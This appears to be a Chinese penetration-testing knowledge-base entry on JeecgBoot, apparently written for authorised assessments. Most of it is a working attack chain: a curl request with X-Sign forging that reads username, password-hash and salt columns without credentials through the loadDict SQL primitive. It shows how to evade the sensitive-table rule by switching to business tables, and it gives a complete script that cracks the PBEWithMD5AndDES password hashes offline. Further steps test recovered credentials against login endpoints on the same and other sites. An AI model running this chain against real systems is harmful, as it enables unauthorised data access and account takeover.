# JeecgBoot 账号表零凭据读取 + 口令离线还原

> 本条不重复 loadDict 原语本身（原语/签名/静态后缀见
> kb `jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀` id=27956；
> `ORDER BY @x.pdf` 读被列白名单拦的列见 id=34966）。这里只补两块此前缺的判据。

## 1. 「敏感表和敏感字段禁止查询」的作用域：只按表名/字段名，不按列形状

同一实例、同一原语、同一天：

| 请求 dictCode | 结果 |
|---|---|
| `sys_user,username,password,1=1 ORDER BY @x.pdf` | `{"code":500,"message":"系统设置了安全规则，敏感表和敏感字段禁止查询"}` |
| `ad_custom,username,password,1=1 ORDER BY @x.pdf` | `{"code":0,"result":[{text,value},...]}` 22 条非空哈希 |
| `ad_custom,username,salt,1=1 ORDER BY @x.pdf` | `{"code":0,...}` salt 列可读 |

结论：这条规则是**按 (表名, 字段) 显式配置的**，出厂只覆盖 `sys_user`、`sys_data_source` 等官方表。
业务扩展表（advert 模块的 ad_custom、订单/会员/代理表等）后加，列名哪怕同样叫 `password`/`salt`/`phone`/`email` 也不进规则。

**打法**：不要只盯 sys_user。系统一旦被二开过，先枚举业务表（`information_schema.tables` 或从 /v3/api-docs 的 controller 名猜），
再按 `username,password,salt` / `username,phone` / `username,email` 这些常见列形状逐张试。
看到 `敏感表和敏感字段禁止查询` 就换表，看到 `白名单校验未通过` 就换 `1=1 ORDER BY @x.pdf` 形式。

请求（X-Sign 需现场复算，盐取自匿名可读的 /js/signMd5Utils-*.js）：

```bash
H='https://<HOST>'; P='/jeecgboot'; SALT='<signMd5Utils 里的盐>'
DC='ad_custom,username,password,1=1 ORDER BY @x.pdf'
SIGN=$(DC="$DC" SALT="$SALT" python3 -c '
import hashlib,json,os
print(hashlib.md5((json.dumps(
    {"x-path-variable":os.environ["DC"],"pageSize":"100"},
    separators=(",",":"),sort_keys=True)+os.environ["SALT"]).encode()).hexdigest().upper())')
curl -sk --noproxy '*' -g "$H$P/sys/dict/loadDict/$DC?pageSize=100" \
  -H "X-Sign: $SIGN" -H "X-TIMESTAMP: $(date +%s%3N)" -H 'X-Version: v3'
```

判据：
- 200 + `code:0` + `result` 有行 → 该列可读。
- `code:500「系统设置了安全规则，敏感表和敏感字段禁止查询」` → 命中敏感规则（**换业务表**，不是签名错）。
- `code:500「白名单校验未通过」` → 三元组不在白名单，改 `1=1 ORDER BY @x.pdf`。
- 401/93B「token为空!」→ 路径末尾没有 anon 后缀。

## 2. 口令存储格式：PBEWithMD5AndDES，明文=用户名、key=口令

JeecgBoot `PasswordUtil` 的口令列不是 BCrypt/MD5，而是：

```
ciphertext = PBEWithMD5AndDES(plaintext = username, password = 用户明文口令, salt = salt 列, iterationCount = 1000)
hash_hex   = ciphertext.hex()
```

所以只要有 `(username, password_hash, salt)` 三元组就是完整验证材料 —— 不需要数据库、不需要源码。

**无源码时的格式自检**：PBE 输出先 PKCS5 补齐到 8 字节块，所以
`密文字节数 = 8*ceil((len(username)+1)/8)`，即
`hash hex 长度 = 16*ceil((len(username)+1)/8)`。
实例观测：32hex×12、16hex×8、48hex×2，21/22 条与公式吻合 → 反推成立。
长度不符的行直接跳过，别把算力浪费在不是该算法的列上（可能是别人的 MD5 或 base64）。

## 3. 离线求 preimage 脚本（零依赖，走 openssl）

PBKDF1(MD5, iters=1000) 得到 16B → `key[0:8] || iv[8:16]`，再 DES-CBC + PKCS5。整段用标准库 + `openssl enc`，
不依赖 pycryptodome（很多执行机 ciphers 轮子里没有）。已实测：len(username)=5/8/10/17 分别产出 16/32/32/48 hex，与观测分布一致。

```python
#!/usr/bin/env python3
# rows.json = [["<username>","<hash_hex>","<salt>"], ...]
# 由 loadDict 分别读 username / password / salt 三列后按行号对齐拼接
import hashlib, itertools, json, subprocess, sys

def derive(pw: str, salt: str, iters: int = 1000):
    s = (salt.encode() + b"\x00" * 8)[:8]      # JCE 要求 8 字节盐
    h = hashlib.md5(pw.encode() + s).digest()  # T_1
    for _ in range(iters - 1):
        h = hashlib.md5(h).digest()            # T_2..T_1000
    return h[:8].hex(), h[8:16].hex()          # key, iv

def pbe_enc(pw: str, salt: str, data: str) -> str:
    k, iv = derive(pw, salt)
    r = subprocess.run(
        ["openssl", "enc", "-des-cbc", "-K", k, "-iv", iv,
         "-provider", "legacy", "-provider", "default"],
        input=data.encode(), capture_output=True)
    if r.returncode != 0:
        raise RuntimeError(r.stderr.decode()[:200])
    return r.stdout.hex()

def hex_len(user: str) -> int:
    return 16 * ((len(user) + 1 + 7) // 8)     # 格式自检

def candidates(user: str, digits_max: int = 6):
    yield user                                  # ① 口令=用户名（最常见）
    for n in range(4, digits_max + 1):          # ② 纯数字弱口令
        for t in itertools.product("0123456789", repeat=n):
            yield "".join(t)
    # ③ 再挂弱口令字典 / 站点名+年份+!@# 等派生

def main(path: str) -> None:
    rows = json.load(open(path))
    hits = 0
    for user, h, salt in rows:
        h = (h or "").strip().lower()
        if not h:
            continue
        if len(h) != hex_len(user):
            print(f"[skip] {user}: hex_len={len(h)} != {hex_len(user)}（非本算法可疑）")
            continue
        for c in candidates(user):
            if pbe_enc(c, salt, user) == h:
                print(f"[HIT] user={user}  password=<REDACTED len={len(c)}>")
                hits += 1
                break
        else:
            print(f"[miss] {user}")
    print(f"== {hits}/{len(rows)} recovered ==")

if __name__ == "__main__":
    main(sys.argv[1])
```

> 若本机有 pycryptodome，可等价替换为：
> `DES.new(h[:8], DES.MODE_CBC, h[8:16]).encrypt(pad(data.encode(), 8)).hex()`。

实例结果（仅记结论，不记明文）：22 条可测哈希中命中 3 条 —— 2 条**口令=用户名**、1 条为 6 位纯数字。
其余 19 条超出 6 位数字 + 用户名变体空间，说明口令策略并未整体失效，**不要把它写成"全站口令可还原"**。

## 4. 拿到的明文怎么用（以及别急着下结论）

- 先在同系统验活：`POST /jeecgboot/sys/mLogin`（无验证码，失败锁按用户名字面串分桶，见 kb id=10524）。
- 跨系统复用通常为 0：本实例 3 条可解明文拿到同客户另一套会员/代理站
  `POST /hall/api/agent/login`（siteCode/currency + geetest4）实测 0/3 成功。
  **跨站登录失败不等于还原错**，要在源系统判。
- 红线：明文口令不入报告、不入知识库；报告只写「可还原 N 条 / 其中 M 条口令=用户名」。

## 5. 定级与量化口径

- 能力：零凭据读取账号表并离线还原口令 = High（读档 + 凭据泄露）；若能进一步用它登入后台则升 Critical。
- 量化分开写：本次 2 张账号表共 66 行（业务表 28 + sys_user 38），手机号 27、邮箱 25、可还原明文 3。
- **同时要写清数据质量**：本实例手机号全为 199/139 测试段与 138000000xx 占位、邮箱 @example.invalid/@example.com 共 17 条，
  真实客户 PII 为 0。即"非预期读取账号表与口令哈希"的能力成立，但影响面是小规模非批量，
  不要拿行数当客户数上报。

## 6. 失败/退化的常见原因

1. 只试 sys_user → 被敏感规则挡住就以为这条路死了。必须换业务表。
2. 业务表的 password 列可能不是 PBE（二开改过）→ 先用 hex 长度公式筛。
3. 盐不是 8 字节 / 被截断 → DES 会抛异常，先打印 salt 长度。
4. 忽略了 pageSize 入签名 → 一律 500「Sign签名校验失败」。
5. 本机走系统代理，代理页回 200 HTML，误判"读到了"。
6. openssl 3.x 缺 `-provider legacy` → `DES-CBC` 报 unsupported；三系 openssl 1.1 无需该参数。